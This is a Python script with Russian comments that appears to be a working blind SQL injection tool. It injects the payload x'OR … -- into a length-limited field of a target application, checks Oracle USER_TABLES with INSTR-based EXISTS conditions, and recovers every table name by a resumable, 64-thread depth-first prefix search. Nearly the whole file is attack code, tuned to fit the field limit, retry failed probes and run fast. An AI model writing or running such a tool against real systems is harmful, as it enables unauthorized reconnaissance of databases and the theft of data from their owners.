"""Перечисление таблиц схемы приложения через слепой канал.

Имя таблицы не читается посимвольно: адрес для извлечения не помещается в
лимит поля вместе с проверкой знака. Вместо этого проверяется наличие
префикса: имена, начинающиеся с P+c, и есть все имена с этим префиксом.

Префикс проверяется вхождением в начало имени:

    EXISTS(SELECT 1 FROM USER_TABLES WHERE INSTR(TABLE_NAME,'ABC')=1)

Такая форма держит префикс в условии один раз, поэтому в лимит поля 100 Б
помещаются префиксы до 36 знаков — длинные имена таблиц не теряются.
Проверка диапазоном BETWEEN ('ABC' и 'ABD') требует префикс дважды и
обрывается на длине около 15 знаков.

Символ префикса ищется перебором алфавита: все кандидаты проверяются одной
волной, берутся все попавшие. Обход в глубину посещает каждый префикс, а
имя таблицы отмечается, когда префикс совпадает с таблицей целиком.

Обход возобновляемый: позиция в дереве префиксов сохраняется после каждого
узла, поэтому длинный перебор можно продолжить с места обрыва.

    python3 meta_tables.py
"""
import json
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from fast import truth  # noqa: E402

PREFIX = "x'OR "
SUFFIX = "--"
LIMIT = 100
ALPHABET = list('0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ_')
DATA = '/vercel/share/v0-project/data/grp'
WORKERS = 64


def check(cond, tries=6):
    """Проба с повтором: оборванный запрос не должен читаться как ложь.

    Проба с якорем идёт по индексу строки реестра и стоит 0,26 с, обычная
    форма уводит запрос в полный просмотр и стоит 2 с. Якорь занимает
    24 байта поля, поэтому длинные условия приходится проверять без него.
    """
    if len(PREFIX + cond + SUFFIX) > LIMIT:
        raise ValueError('условие не помещается в лимит поля (%d B)' % len(PREFIX + cond + SUFFIX))
    for attempt in range(tries):
        value = truth(cond, anchored=True)
        if value is not None:
            return value
        time.sleep(0.5)
    raise RuntimeError('проба без ответа: %s' % cond[:70])


def prefix_cond(prefix):
    return "EXISTS(SELECT 1 FROM USER_TABLES WHERE INSTR(TABLE_NAME,'%s')=1)" % prefix


def name_cond(name):
    return "EXISTS(SELECT 1 FROM USER_TABLES WHERE TABLE_NAME='%s')" % name


def children(prefix):
    """Символы, продолжающие префикс: одна волна проб по всему алфавиту."""
    def one(ch):
        try:
            return ch, bool(check(prefix_cond(prefix + ch)))
        except ValueError:
            return ch, False

    with ThreadPoolExecutor(max_workers=WORKERS) as pool:
        results = list(pool.map(one, ALPHABET))
    return [ch for ch, hit in results if hit]


def is_name(name):
    try:
        return bool(check(name_cond(name)))
    except ValueError:
        return False


def path():
    return os.path.join(DATA, 'schema_tables.json')


def load_state():
    if not os.path.exists(path()):
        return {'names': [], 'stack': [['', 0]]}
    try:
        saved = json.load(open(path(), encoding='utf-8'))
    except ValueError:
        saved = {}
    names = saved.get('tables', [])
    stack = saved.get('stack') or [['', 0]]
    return {'names': names, 'stack': stack}


def save_state(state):
    with open(path(), 'w', encoding='utf-8') as fh:
        json.dump({'generatedAt': '2026-12-21',
                   'count': len(state['names']),
                   'tables': state['names'],
                   'stack': state['stack']},
                  fh, ensure_ascii=False, indent=1)


def main():
    state = load_state()
    print('найдено ранее: %d, глубина обхода: %d'
          % (len(state['names']), len(state['stack'])), flush=True)

    while state['stack']:
        frame = state['stack'][-1]
        prefix, idx = frame[0], frame[1]
        if len(frame) < 3:
            kids = children(prefix)
            frame.append(kids)
        kids = frame[2]
        if idx >= len(kids):
            state['stack'].pop()
            save_state(state)
            continue
        frame[1] = idx + 1
        child = prefix + kids[idx]
        if is_name(child) and child not in state['names']:
            state['names'].append(child)
            print('  %s (%d)' % (child, len(state['names'])), flush=True)
        state['stack'].append([child, 0])
        save_state(state)

    print('таблиц: %d' % len(state['names']), flush=True)
    save_state(state)


if __name__ == '__main__':
    main()
